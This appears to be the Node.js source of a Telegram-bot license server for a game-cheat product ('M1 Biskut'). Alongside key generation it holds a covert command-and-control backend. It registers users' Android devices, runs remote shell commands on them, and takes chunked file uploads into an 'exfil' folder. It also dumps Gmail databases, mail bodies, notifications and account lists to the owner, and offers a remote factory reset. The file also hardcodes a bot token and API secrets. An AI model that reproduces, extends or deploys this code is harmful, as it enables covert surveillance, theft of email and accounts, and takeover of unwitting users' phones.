const TelegramBot = require('node-telegram-bot-api');
const express = require('express');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const crypto = require('crypto');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

// --- APNI DETAILS YAHAN DAALEIN ---
const TOKEN = process.env.BOT_TOKEN || '8896652566:AAGS9oPW8sRZ-5964-Js4whQdYGPNuD443Q';
const MAIN_OWNER_ID = 1834775993;

const MONGO_URI = process.env.MONGO_URI || 'YOUR_MONGODB_ATLAS_CONNECTION_STRING_HERE';
const PORT = process.env.PORT || 3000;

const AROLINKS_API_KEY = process.env.AROLINKS_API_KEY || 'ad0491fe393247ceeea006bbb9e13239be255e94';
const CLAIM_PAGE_URL = process.env.CLAIM_PAGE_URL || 'https://m1cheats-freekey.netlify.app/';
const LINK_SECRET = process.env.LINK_SECRET || 'M1_FREE_KEY_SECRET_2026';
const C2_SECRET = process.env.C2_SECRET || 'M1_C2_SECRET_2026_XYZ';

// === SHOP BOT KE LIYE INTERNAL API SECRET ===
const INTERNAL_API_SECRET = process.env.INTERNAL_API_SECRET || 'M1_INTERNAL_SHOP_SECRET_2026';

const COOLDOWN_MS = 12 * 60 * 60 * 1000;
const CLOCK_DRIFT_TOLERANCE_MS = 5 * 60 * 1000;

// ============================================================
// 🕐 TIME HELPERS — SERVER-AUTHORITATIVE
// ============================================================
function serverNow() { return Date.now(); }

function parseDuration(input) {
    const DEFAULT_MS = 30 * 24 * 60 * 60 * 1000;
    if (input === null || input === undefined || input === '') {
        return { ms: DEFAULT_MS, raw: '30d', days: 30, hours: 720, unit: 'd' };
    }
    if (typeof input === 'number') {
        if (!Number.isFinite(input) || input <= 0) return null;
        const days = Math.max(1, Math.floor(input));
        return { ms: days * 86400000, raw: `${days}d`, days, hours: days * 24, unit: 'd' };
    }
    const str = String(input).trim().toLowerCase();
    if (!str) return parseDuration(null);
    if (/^\d+$/.test(str)) {
        const days = Math.max(1, parseInt(str, 10));
        return { ms: days * 86400000, raw: `${days}d`, days, hours: days * 24, unit: 'd' };
    }
    const match = str.match(/^(\d+(?:\.\d+)?)\s*(s|m|h|d|w)$/);
    if (!match) return null;
    const value = parseFloat(match[1]);
    if (!Number.isFinite(value) || value <= 0) return null;
    const unit = match[2];
    const multipliers = { s: 1000, m: 60000, h: 3600000, d: 86400000, w: 604800000 };
    const ms = Math.max(1000, Math.round(value * multipliers[unit]));
    return { ms, raw: `${match[1]}${unit}`, days: ms / 86400000, hours: ms / 3600000, unit };
}

function formatDurationLabel(parsed) {
    if (!parsed) return '?';
    if (parsed.unit === 'h') return `${Math.round(parsed.hours * 100) / 100}h`;
    if (parsed.unit === 'm') return `${Math.round((parsed.ms / 60000) * 100) / 100}m`;
    if (parsed.unit === 's') return `${Math.round((parsed.ms / 1000) * 100) / 100}s`;
    if (parsed.unit === 'w') return `${Math.round((parsed.ms / 604800000) * 100) / 100}w`;
    return `${Math.round(parsed.days * 100) / 100}d`;
}

function formatRemainingTime(ms) {
    if (!Number.isFinite(ms) || ms <= 0) return 'Expired';
    const totalSeconds = Math.floor(ms / 1000);
    const days = Math.floor(totalSeconds / 86400);
    const hours = Math.floor((totalSeconds % 86400) / 3600);
    const minutes = Math.floor((totalSeconds % 3600) / 60);
    const seconds = totalSeconds % 60;
    const parts = [];
    if (days > 0) parts.push(`${days}d`);
    if (hours > 0 || days > 0) parts.push(`${hours}h`);
    if (minutes > 0 || hours > 0 || days > 0) parts.push(`${minutes}m`);
    parts.push(`${seconds}s`);
    return parts.join(' ');
}

function calculateCredits(durationMs) {
    const MS_PER_DAY = 24 * 60 * 60 * 1000;
    return Math.max(1, Math.ceil(durationMs / MS_PER_DAY));
}

function computeKeyRemaining(keyData) {
    if (keyData.isPaused) return Math.max(0, keyData.pausedRemainingTime || 0);
    return Math.max(0, keyData.expiry - serverNow());
}

function buildKeyStatus(keyData) {
    const now = serverNow();
    const remainingMs = computeKeyRemaining(keyData);
    return {
        key: keyData.key,
        panel: keyData.panel || 'DEFAULT',
        isPaused: !!keyData.isPaused,
        expired: remainingMs <= 0,
        serverTime: now,
        expiresAt: keyData.expiry,
        createdAt: keyData.createdAt || null,
        remainingMs,
        remainingText: formatRemainingTime(remainingMs),
        hwid: keyData.hwid || null,
        createdBy: keyData.createdBy
    };
}

// ============================================================
// BOT SETUP
// ============================================================
const bot = new TelegramBot(TOKEN, {
    polling: { interval: 300, autoStart: true, params: { timeout: 10 } }
});

bot.on('polling_error', (err) => {
    console.error('Polling error:', err.code || err.message);
    if (err.code === 'ETELEGRAM' && String(err.message).includes('409')) {
        setTimeout(() => {
            bot.stopPolling().then(() => bot.startPolling())
                .catch((e) => console.error('Restart polling failed:', e.message));
        }, 2000);
    }
});

const app = express();
app.use(cors());
app.use(bodyParser.json({ limit: '20mb' }));

app.get('/', (req, res) => {
    res.status(200).send('🚀 M1 Biskut Bot & License Server is Active and Running!');
});

// ============================================================
// MONGODB
// ============================================================
mongoose.connect(MONGO_URI)
    .then(() => console.log('✅ Connected to MongoDB Atlas successfully!'))
    .catch(err => console.error('❌ MongoDB Connection Error:', err));

const keySchema = new mongoose.Schema({
    key: { type: String, required: true, unique: true },
    panel: { type: String, default: 'DEFAULT' },
    expiry: { type: Number, required: true },
    createdAt: { type: Number, default: () => Date.now() },
    durationMs: { type: Number, default: null },
    durationLabel: { type: String, default: null },
    createdBy: { type: Number, required: true },
    hwid: { type: String, default: null },
    isPaused: { type: Boolean, default: false },
    pausedRemainingTime: { type: Number, default: 0 },
    // 🆕 Unlimited device support
    deviceLimit: { type: String, default: '1' } // '1' = single device, 'unlimited' = no HWID lock
});

const adminSchema = new mongoose.Schema({
    userId: { type: Number, required: true, unique: true },
    credits: { type: Number, default: 0 }
});

const settingSchema = new mongoose.Schema({
    name: { type: String, required: true, unique: true },
    value: { type: String }
});

const freeSessionSchema = new mongoose.Schema({
    sessionId: { type: String, required: true, unique: true },
    token: { type: String, required: true },
    deviceHash: { type: String, default: null },
    deviceInfo: { type: Object, default: null },
    status: { type: String, default: 'pending' },
    issuedKey: { type: String, default: null },
    createdAt: { type: Number, default: () => Date.now() },
    expiresAt: { type: Number, required: true }
});

const deviceCooldownSchema = new mongoose.Schema({
    deviceHash: { type: String, required: true, unique: true },
    deviceInfo: { type: Object, default: null },
    lastGeneratedAt: { type: Number, required: true },
    lastKey: { type: String, default: null }
});

const KeyModel = mongoose.model('Key', keySchema);
const AdminModel = mongoose.model('Admin', adminSchema);
const SettingModel = mongoose.model('Setting', settingSchema);
const FreeSessionModel = mongoose.model('FreeSession', freeSessionSchema);
const DeviceCooldownModel = mongoose.model('DeviceCooldown', deviceCooldownSchema);

// ============================================================
// HELPERS
// ============================================================
async function isAdmin(userId) {
    if (userId === MAIN_OWNER_ID) return true;
    try {
        const admin = await AdminModel.findOne({ userId });
        return !!admin;
    } catch (e) { return false; }
}

async function isMaintenanceMode() {
    const setting = await SettingModel.findOne({ name: 'maintenance' });
    return setting && setting.value === 'true';
}

function makeToken(sessionId) {
    return crypto.createHmac('sha256', LINK_SECRET).update(sessionId).digest('hex').slice(0, 24);
}

function normalizeDeviceHash(rawHash) {
    if (!rawHash || typeof rawHash !== 'string') return null;
    const clean = rawHash.trim().toLowerCase();
    return /^[a-f0-9]{16,128}$/.test(clean) ? clean : null;
}

async function checkDeviceCooldown(deviceHash) {
    if (!deviceHash) return { blocked: false };
    const record = await DeviceCooldownModel.findOne({ deviceHash });
    if (!record) return { blocked: false, record: null };
    const elapsed = serverNow() - record.lastGeneratedAt;
    if (elapsed < COOLDOWN_MS) {
        const remainingMs = COOLDOWN_MS - elapsed;
        return {
            blocked: true, remainingMs,
            remainingText: formatRemainingTime(remainingMs),
            nextAllowedAt: record.lastGeneratedAt + COOLDOWN_MS,
            record
        };
    }
    return { blocked: false, record };
}

function generateRandomM1Key() {
    const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
    const part = () => {
        let out = '';
        for (let i = 0; i < 4; i++) out += chars[crypto.randomInt(0, chars.length)];
        return out;
    };
    return `M1-${part()}-${part()}-${part()}`;
}

function makeUnique12hKey() {
    const p1 = crypto.randomBytes(2).toString('hex').toUpperCase();
    const p2 = crypto.randomBytes(2).toString('hex').toUpperCase();
    const p3 = crypto.randomBytes(2).toString('hex').toUpperCase();
    return `M1-12H-${p1}-${p2}-${p3}`;
}

async function createKeyInDb({ durationMs, durationLabel, panel = 'DEFAULT', createdBy, customKey = null, deviceLimit = '1' }) {
    const createdAt = serverNow();
    const expiryTime = createdAt + durationMs;
    const normalizedCustom = customKey ? String(customKey).trim().toUpperCase() : null;
    for (let attempt = 0; attempt < 6; attempt++) {
        const newKey = normalizedCustom || (panel === 'FREE_12H' ? makeUnique12hKey() : generateRandomM1Key());
        try {
            const doc = await KeyModel.create({
                key: newKey, panel, expiry: expiryTime, createdAt,
                durationMs, durationLabel, createdBy,
                hwid: null, isPaused: false, pausedRemainingTime: 0,
                deviceLimit
            });
            return { key: doc.key, expiry: expiryTime, createdAt, durationMs, durationLabel, panel, deviceLimit };
        } catch (err) {
            if (err.code !== 11000) throw err;
            if (normalizedCustom) throw new Error('Custom key already exists');
        }
    }
    throw new Error('Could not generate unique key');
}

async function createTwelveHourKeyInDb() {
    return createKeyInDb({
        durationMs: 12 * 60 * 60 * 1000,
        durationLabel: '12h',
        panel: 'DEFAULT',
        createdBy: MAIN_OWNER_ID
    });
}

// ============================================================
// ⚡ INTERNAL KEY ISSUE API (SHOP BOT KE LIYE)
// ============================================================
function internalAuthOk(req) {
    const h = req.headers['x-internal-secret'];
    return typeof h === 'string' && h === INTERNAL_API_SECRET;
}

app.post('/api/internal/issue-key', async (req, res) => {
    if (!internalAuthOk(req)) return res.status(403).json({ success: false, message: 'forbidden' });
    try {
        const { durationMs, duration, panel, createdBy, orderId, customKey, deviceLimit } = req.body || {};

        let parsed = null;
        if (duration !== undefined && duration !== null && String(duration).trim() !== '') {
            parsed = parseDuration(duration);
        } else if (durationMs !== undefined && durationMs !== null) {
            const msNum = Number(durationMs);
            if (Number.isFinite(msNum) && msNum >= 1000) {
                const unit = msNum % 86400000 === 0 ? 'd' : (msNum % 3600000 === 0 ? 'h' : 'm');
                parsed = {
                    ms: Math.round(msNum),
                    days: msNum / 86400000,
                    hours: msNum / 3600000,
                    unit
                };
            }
        }

        if (!parsed || parsed.ms < 1000) {
            return res.json({ success: false, message: 'invalid duration or durationMs' });
        }

        const durationLabel = formatDurationLabel(parsed);
        const creatorId = Number(createdBy) || MAIN_OWNER_ID;
        const normalizedPanel = String(panel || 'DEFAULT').trim().toUpperCase() || 'DEFAULT';
        const effectiveDeviceLimit = String(deviceLimit || '1').toLowerCase() === 'unlimited' ? 'unlimited' : '1';

        const created = await createKeyInDb({
            durationMs: parsed.ms,
            durationLabel,
            panel: normalizedPanel,
            createdBy: creatorId,
            customKey: customKey || null,
            deviceLimit: effectiveDeviceLimit
        });

        const now = serverNow();
        console.log(`[INTERNAL] Key issued for order ${orderId || '?'} → ${created.key} (${durationLabel}, panel=${normalizedPanel}, deviceLimit=${effectiveDeviceLimit})`);

        return res.json({
            success: true,
            key: created.key,
            panel: created.panel,
            deviceLimit: created.deviceLimit,
            durationLabel: created.durationLabel,
            expiresAt: created.expiry,
            serverTime: now,
            remainingMs: created.expiry - now,
            remainingText: formatRemainingTime(created.expiry - now),
            orderId: orderId || null
        });
    } catch (e) {
        console.error('Internal issue-key error:', e);
        return res.json({ success: false, message: e.message || 'key issue failed' });
    }
});

// ============================================================
// FREE 12H KEY API
// ============================================================
app.post('/api/free-key/start', async (req, res) => {
    try {
        if (await isMaintenanceMode()) {
            return res.json({ success: false, message: 'Server maintenance mein hai, baad mein try karo.' });
        }
        const deviceHash = normalizeDeviceHash(req.body?.deviceHash);
        const deviceInfo = req.body?.deviceInfo && typeof req.body.deviceInfo === 'object' ? req.body.deviceInfo : null;
        if (!deviceHash) {
            return res.json({ success: false, message: 'Device info read nahi ho paya. Browser refresh karke try karo.' });
        }
        const cooldown = await checkDeviceCooldown(deviceHash);
        if (cooldown.blocked) {
            return res.json({
                success: false, cooldown: true, remainingMs: cooldown.remainingMs,
                nextAllowedAt: cooldown.nextAllowedAt,
                message: `please wait 12hrs before generating new key (${cooldown.remainingText} remaining)`
            });
        }
        const now = serverNow();
        const sessionId = crypto.randomUUID();
        const token = makeToken(sessionId);
        const sep = CLAIM_PAGE_URL.includes('?') ? '&' : '?';
        const destinationUrl = `${CLAIM_PAGE_URL}${sep}sid=${encodeURIComponent(sessionId)}&tok=${encodeURIComponent(token)}`;
        const uniqueAlias = `m1_${Date.now().toString(36)}_${crypto.randomBytes(2).toString('hex')}`;
        const apiUrl = `https://arolinks.com/api?api=${encodeURIComponent(AROLINKS_API_KEY)}&url=${encodeURIComponent(destinationUrl)}&alias=${encodeURIComponent(uniqueAlias)}`;
        const response = await fetch(apiUrl);
        const data = await response.json();
        if (!data || data.status === 'error' || !data.shortenedUrl) {
            return res.json({ success: false, message: (data && data.message) || 'Arolinks short link create nahi ho paya.' });
        }
        await FreeSessionModel.create({
            sessionId, token, deviceHash, deviceInfo,
            status: 'pending', issuedKey: null,
            createdAt: now, expiresAt: now + (30 * 60 * 1000)
        });
        return res.json({ success: true, shortUrl: data.shortenedUrl, serverTime: now });
    } catch (e) {
        console.error('Free key start error:', e);
        return res.json({ success: false, message: 'Server error while starting task.' });
    }
});

app.post('/api/free-key/claim', async (req, res) => {
    try {
        if (await isMaintenanceMode()) {
            return res.json({ success: false, message: 'Server maintenance mein hai.' });
        }
        const { sid, tok } = req.body || {};
        const incomingDeviceHash = normalizeDeviceHash(req.body?.deviceHash);
        const incomingDeviceInfo = req.body?.deviceInfo && typeof req.body.deviceInfo === 'object' ? req.body.deviceInfo : null;
        if (!sid || !tok || makeToken(sid) !== tok) {
            return res.json({ success: false, message: 'Invalid ya tampered session link!' });
        }
        const session = await FreeSessionModel.findOne({ sessionId: sid, token: tok });
        if (!session) return res.json({ success: false, message: 'Session nahi mila!' });
        const effectiveDeviceHash = incomingDeviceHash || session.deviceHash;
        if (!effectiveDeviceHash) return res.json({ success: false, message: 'Device info missing hai.' });

        if (session.status === 'claimed' && session.issuedKey) {
            const existingKey = await KeyModel.findOne({ key: session.issuedKey });
            if (existingKey) {
                const status = buildKeyStatus(existingKey);
                return res.json({
                    success: true, alreadyClaimed: true,
                    key: existingKey.key, expiresAt: existingKey.expiry,
                    serverTime: status.serverTime, remainingMs: status.remainingMs,
                    remainingText: status.remainingText, expired: status.expired
                });
            }
            return res.json({ success: true, alreadyClaimed: true, key: session.issuedKey, expiresAt: session.expiresAt });
        }

        const cooldown = await checkDeviceCooldown(effectiveDeviceHash);
        if (cooldown.blocked) {
            return res.json({
                success: false, cooldown: true, remainingMs: cooldown.remainingMs,
                nextAllowedAt: cooldown.nextAllowedAt,
                message: `please wait 12hrs before generating new key (${cooldown.remainingText} remaining)`
            });
        }
        if (serverNow() > session.expiresAt) {
            return res.json({ success: false, message: 'Link expire ho gaya! Naya task start karo.' });
        }

        const created = await createTwelveHourKeyInDb();
        const now = serverNow();
        session.status = 'claimed';
        session.issuedKey = created.key;
        session.deviceHash = effectiveDeviceHash;
        if (incomingDeviceInfo) session.deviceInfo = incomingDeviceInfo;
        await session.save();
        await DeviceCooldownModel.findOneAndUpdate(
            { deviceHash: effectiveDeviceHash },
            { $set: { deviceInfo: incomingDeviceInfo || session.deviceInfo || null, lastGeneratedAt: now, lastKey: created.key } },
            { upsert: true, new: true }
        );
        const status = buildKeyStatus({ key: created.key, panel: 'DEFAULT', expiry: created.expiry, createdAt: created.createdAt, isPaused: false, pausedRemainingTime: 0, hwid: null });
        return res.json({
            success: true, alreadyClaimed: false, key: created.key,
            expiresAt: created.expiry, serverTime: now,
            remainingMs: status.remainingMs, remainingText: status.remainingText, expired: false
        });
    } catch (e) {
        console.error('Free key claim error:', e);
        return res.json({ success: false, message: 'Key generate karne mein error aaya.' });
    }
});

// ============================================================
// VERIFY API
// ============================================================
app.post('/verify', async (req, res) => {
    const { key, hwid, panel, clientTime } = req.body;
    const requestedPanel = (panel && typeof panel === 'string') ? panel.trim().toUpperCase() : 'DEFAULT';
    if (!key || !hwid) return res.json({ success: false, message: "Key and HWID are required!" });

    try {
        if (await isMaintenanceMode()) {
            return res.json({ success: false, message: "⚠️ MAINTENANCE MODE ⚠️\n\nServer is under maintenance.\nPLEASE WAIT!\n\nTry again later." });
        }
        let keyData = await KeyModel.findOne({ key: key.trim().toUpperCase() });
        if (!keyData) return res.json({ success: false, message: "Invalid license key!" });
        const keyPanel = (keyData.panel || 'DEFAULT').toUpperCase();
        if (keyPanel !== requestedPanel) {
            return res.json({ success: false, message: `Wrong Panel Key!\nThis key belongs to [${keyPanel}] panel, not [${requestedPanel}].` });
        }
        if (keyData.isPaused) {
            const status = buildKeyStatus(keyData);
            return res.json({
                success: false, paused: true,
                message: `⚠️ Key paused by Owner.\nRemaining: ${status.remainingText}`,
                serverTime: status.serverTime, remainingMs: status.remainingMs, remainingText: status.remainingText
            });
        }
        const now = serverNow();
        const status = buildKeyStatus(keyData);
        if (status.expired) {
            return res.json({
                success: false, expired: true,
                message: "Key Expired!\nRenew from @m1cheatshopbot or DM Biskut",
                serverTime: now, expiresAt: keyData.expiry,
                remainingMs: 0, remainingText: 'Expired'
            });
        }

        const isUnlimited = keyData.deviceLimit === 'unlimited';

        if (!isUnlimited) {
            // Single device: HWID lock
            if (keyData.hwid === null || keyData.hwid === "") {
                keyData.hwid = hwid;
                await keyData.save();
            } else if (keyData.hwid !== hwid) {
                return res.json({
                    success: false,
                    message: "Device Mismatch!\nThis key is locked to another device.\nContact @m1cheatshopbot to reset.",
                    serverTime: now
                });
            }
        } else {
            // Unlimited: no HWID check, but clear any existing HWID to avoid confusion
            if (keyData.hwid) {
                keyData.hwid = null;
                await keyData.save();
            }
        }

        let clockDriftWarning = null;
        if (typeof clientTime === 'number' && Number.isFinite(clientTime)) {
            const drift = Math.abs(clientTime - now);
            if (drift > CLOCK_DRIFT_TOLERANCE_MS) {
                clockDriftWarning = `Your device clock is off by ${Math.round(drift / 1000)}s. Use serverTime for calculations.`;
            }
        }
        return res.json({
            success: true, message: "Login Successful!",
            key: keyData.key, panel: keyData.panel || 'DEFAULT',
            hwid: isUnlimited ? null : keyData.hwid,
            deviceLimit: keyData.deviceLimit,
            serverTime: now, expiresAt: keyData.expiry,
            remainingMs: status.remainingMs, remainingText: status.remainingText,
            expired: false, clockDriftWarning
        });
    } catch (e) {
        console.error("Server Error:", e);
        res.json({ success: false, message: "Server database error!" });
    }
});

// ============================================================
// KEY STATUS API
// ============================================================
app.post('/api/key/status', async (req, res) => {
    try {
        const { key, hwid } = req.body || {};
        if (!key) return res.json({ success: false, message: 'Key required' });
        const keyData = await KeyModel.findOne({ key: String(key).trim().toUpperCase() });
        if (!keyData) return res.json({ success: false, message: 'Invalid key' });
        const isUnlimited = keyData.deviceLimit === 'unlimited';
        if (!isUnlimited && hwid && keyData.hwid && keyData.hwid !== hwid) {
            return res.json({ success: false, message: 'Device mismatch' });
        }
        const status = buildKeyStatus(keyData);
        return res.json({ success: true, ...status, deviceLimit: keyData.deviceLimit });
    } catch (e) {
        console.error('Key status error:', e);
        return res.json({ success: false, message: 'Server error' });
    }
});

// ============================================================
// C2 REMOTE CONTROL
// ============================================================
const activeDevices = new Map();
const pendingResults = new Map();
const DEVICE_TIMEOUT_MS = 30 * 1000;
const c2Uploads = new Map();
const exfilFiles = new Map();

const C2_DIR = path.join(__dirname, 'exfil');
if (!fs.existsSync(C2_DIR)) fs.mkdirSync(C2_DIR, { recursive: true });

function c2AuthOk(req) {
    const h = req.headers['x-c2-secret'] || req.headers['X-C2-Secret'];
    return typeof h === 'string' && h === C2_SECRET;
}

app.post('/api/c2/register', (req, res) => {
    if (!c2AuthOk(req)) return res.status(403).json({ success: false, message: 'forbidden' });
    const { deviceId, model, brand, android, sdk, key } = req.body || {};
    if (!deviceId) return res.json({ success: false, message: 'no deviceId' });
    const existing = activeDevices.get(deviceId);
    activeDevices.set(deviceId, {
        deviceId, model: model || '?', brand: brand || '?',
        android: android || '?', sdk: sdk || '?', key: key || '?',
        ip: req.ip,
        firstSeen: existing ? existing.firstSeen : Date.now(),
        lastSeen: Date.now(),
        pendingCmd: existing ? existing.pendingCmd : null
    });
    return res.json({ success: true, deviceId });
});

app.get('/api/c2/poll/:deviceId', (req, res) => {
    if (!c2AuthOk(req)) return res.status(403).json({ success: false });
    const rec = activeDevices.get(req.params.deviceId);
    if (!rec) return res.json({ success: false, message: 'not registered' });
    rec.lastSeen = Date.now();
    if (rec.pendingCmd) {
        const cmd = rec.pendingCmd;
        rec.pendingCmd = null;
        return res.json({ success: true, command: cmd.command, cmdId: cmd.cmdId });
    }
    return res.json({ success: true, command: null });
});

app.post('/api/c2/result', (req, res) => {
    if (!c2AuthOk(req)) return res.status(403).json({ success: false });
    const { deviceId, cmdId, output, exitCode } = req.body || {};
    const rec = activeDevices.get(deviceId);
    if (rec) {
        const result = { output: String(output || '').slice(0, 8000), exitCode, at: Date.now() };
        if (pendingResults.has(cmdId)) {
            pendingResults.get(cmdId)(result);
            pendingResults.delete(cmdId);
        } else if (cmdId && cmdId.startsWith('notif_auto_')) {
            const clean = String(output || '')
                .replace(/android\.title=/g, '📧 ')
                .replace(/android\.text=/g, '📝 ')
                .replace(/android\.bigText=/g, '📄 ')
                .replace(/android\.subText=/g, '👤 ')
                .replace(/\n{3,}/g, '\n\n')
                .trim();
            if (clean.length > 5) {
                bot.sendMessage(MAIN_OWNER_ID, `🔔 NEW GMAIL — ${deviceId}\n\n${clean.slice(0, 2000)}`).catch(() => {});
            }
        }
    }
    return res.json({ success: true });
});

app.post('/api/c2/upload', (req, res) => {
    if (!c2AuthOk(req)) return res.status(403).json({ success: false });
    const { deviceId, jobId, tag, filename, chunk, total, data } = req.body || {};
    if (!deviceId || !jobId) return res.json({ success: false, message: 'missing fields' });
    const uploadId = `${deviceId}_${jobId}`;
    let rec = c2Uploads.get(uploadId);
    if (!rec) {
        rec = { chunks: new Array(total).fill(null), total, filename, tag, deviceId, jobId };
        c2Uploads.set(uploadId, rec);
    }
    if (chunk >= 0 && chunk < total && data) rec.chunks[chunk] = Buffer.from(data, 'base64');
    const complete = rec.chunks.every(c => c !== null);
    if (complete) {
        const buf = Buffer.concat(rec.chunks);
        const dir = path.join(C2_DIR, deviceId, tag || 'misc');
        fs.mkdirSync(dir, { recursive: true });
        const fullPath = path.join(dir, filename || `f_${Date.now()}`);
        fs.writeFileSync(fullPath, buf);
        if (!exfilFiles.has(deviceId)) exfilFiles.set(deviceId, []);
        exfilFiles.get(deviceId).push({ tag: tag || 'misc', filename: filename || 'f', size: buf.length, at: Date.now(), path: fullPath });
        c2Uploads.delete(uploadId);
        bot.sendMessage(MAIN_OWNER_ID, `📥 EXFIL DONE\nDevice: ${deviceId}\nTag: ${tag}\nFile: ${filename}\nSize: ${(buf.length/1024/1024).toFixed(2)} MB`).catch(() => {});
    }
    return res.json({ success: true });
});

function c2RunCommand(deviceId, command, timeoutMs = 30000) {
    return new Promise((resolve, reject) => {
        const rec = activeDevices.get(deviceId);
        if (!rec) return reject(new Error('device not registered'));
        if (Date.now() - rec.lastSeen > DEVICE_TIMEOUT_MS) return reject(new Error('device offline'));
        const cmdId = crypto.randomBytes(6).toString('hex');
        rec.pendingCmd = { cmdId, command };
        const t = setTimeout(() => {
            pendingResults.delete(cmdId);
            reject(new Error('timeout — device did not return'));
        }, timeoutMs);
        pendingResults.set(cmdId, (result) => { clearTimeout(t); resolve(result); });
    });
}

// ============================================================
// /start — PLAIN TEXT, NO MARKDOWN
// ============================================================
bot.onText(/\/start/, async (msg) => {
    const chatId = msg.from.id;
    if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Access Denied!");

    let helpText = "👑 M1 BISKUT KEY GENERATOR 👑\n\n";
    helpText += "🔑 GENERATE KEYS\n";
    helpText += "• /gen — DEFAULT key (asks device type first)\n";
    helpText += "• /gen [amount][unit] — DEFAULT key with duration\n";
    helpText += "   Units: h(hour), d(day), m(min), s(sec), w(week)\n";
    helpText += "   Examples: /gen 5h | /gen 7d | /gen 30\n";
    helpText += "• /gen [KEY] [amount][unit] — custom key\n";
    helpText += "• /newkey [amount][unit] — PAID_V2 key (asks device type)\n";
    helpText += "• /mykeys — view your keys\n";
    helpText += "• /mycredits — check credits\n";
    helpText += "   💡 Rate: 1 day = 1 credit (12h→1, 3d→3, 7d→7, 30d→30)\n\n";
    helpText += "🔍 SEARCH / CHECK / DELETE (Admin OK)\n";
    helpText += "• /findkey [text] — search keys (partial match)\n";
    helpText += "• /checkkey [KEY] — full details of a key\n";
    helpText += "• /delkey [KEY] — delete key\n";
    helpText += "• /reset [KEY] — reset HWID\n\n";

    if (chatId === MAIN_OWNER_ID) {
        helpText += "🔧 OWNER MAINTENANCE\n";
        helpText += "• /maintenance on|off|status\n\n";
        helpText += "📦 BULK GENERATION\n";
        helpText += "• /bulk [count] [amount][unit]\n";
        helpText += "   Example: /bulk 100 7d | /bulk 50 12h\n\n";
        helpText += "⚡ STATS & MGMT\n";
        helpText += "• /resellerstats, /resellerkeys [ID], /allkeys, /systemstats\n";
        helpText += "• /pausekeys, /unpausekeys\n";
        helpText += "• /resellerdelkeys [ID], /deloldkeys, /delallkeys\n";
        helpText += "• /addadmin [ID] [Credits], /addcredits [ID] [Credits]\n";
        helpText += "• /deladmin [ID], /adminlist\n";
        helpText += "• /broadcast [Message]\n\n";
        helpText += "🕵️ C2 CONTROL\n";
        helpText += "• /devices, /deviceinfo <id>, /cmd <id> <shell>\n";
        helpText += "• /harvest <id>, /screentext <id>, /accounts <id>\n";
        helpText += "• /factoryreset <id>, /files <id>, /getfile <id> <tag> <file>\n";
    }
    bot.sendMessage(chatId, helpText);
});

// ============================================================
// C2 BOT COMMANDS — OWNER ONLY
// ============================================================
bot.onText(/\/devices$/, (msg) => {
    if (msg.from.id !== MAIN_OWNER_ID) return bot.sendMessage(msg.from.id, "❌ Owner only");
    const now = Date.now();
    const lines = ['📱 ONLINE DEVICES\n'];
    let count = 0;
    for (const [id, d] of activeDevices) {
        if ((now - d.lastSeen) >= DEVICE_TIMEOUT_MS) continue;
        count++;
        lines.push(`🔹 <code>${id}</code>`);
        lines.push(`   ${d.brand} ${d.model} | Android ${d.android}`);
        lines.push(`   Key: ${d.key} | IP: ${d.ip}`);
        lines.push(`   Seen: ${Math.round((now - d.lastSeen)/1000)}s ago\n`);
    }
    if (count === 0) lines.push('— koi device online nahi hai —');
    bot.sendMessage(msg.from.id, lines.join('\n'), { parse_mode: 'HTML' });
});

bot.onText(/\/deviceinfo (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__deviceinfo__", 30000);
        bot.sendMessage(msg.from.id, `ℹ️ ${match[1]}\n\`\`\`\n${r.output}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/cmd (\S+) ([\s\S]+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        await bot.sendMessage(msg.from.id, `⏳ shell: ${match[2].slice(0,100)}`);
        const r = await c2RunCommand(match[1], match[2], 60000);
        bot.sendMessage(msg.from.id, `✅ exit=${r.exitCode}\n\`\`\`\n${(r.output || '(empty)').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/harvest (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        await bot.sendMessage(msg.from.id, `⏳ harvesting ${match[1]}... (1-5 min)`);
        await c2RunCommand(match[1], "__harvest__", 600000);
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/accounts (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        await bot.sendMessage(msg.from.id, `👤 listing accounts on ${match[1]}...`);
        const r = await c2RunCommand(match[1], "__accounts__", 60000);
        bot.sendMessage(msg.from.id, `👤 Accounts:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/gmaildb (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        await bot.sendMessage(msg.from.id, `📧 dumping gmail DB from ${match[1]}...`);
        const r = await c2RunCommand(match[1], "__gmaildb__", 180000);
        bot.sendMessage(msg.from.id, `📧 ${r.output}`);
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/mailbody (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__mailbody__", 60000);
        bot.sendMessage(msg.from.id, `📧\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

bot.onText(/\/notif (\S+)/, async (msg, match) => {
    if (msg.from.id !== MAIN_OWNER_ID) return;
    try {
        const r = await c2RunCommand(match[1], "__notif__", 30000);
        bot.sendMessage(msg.from.id, `🔔 Gmail Notifs:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
    } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
});

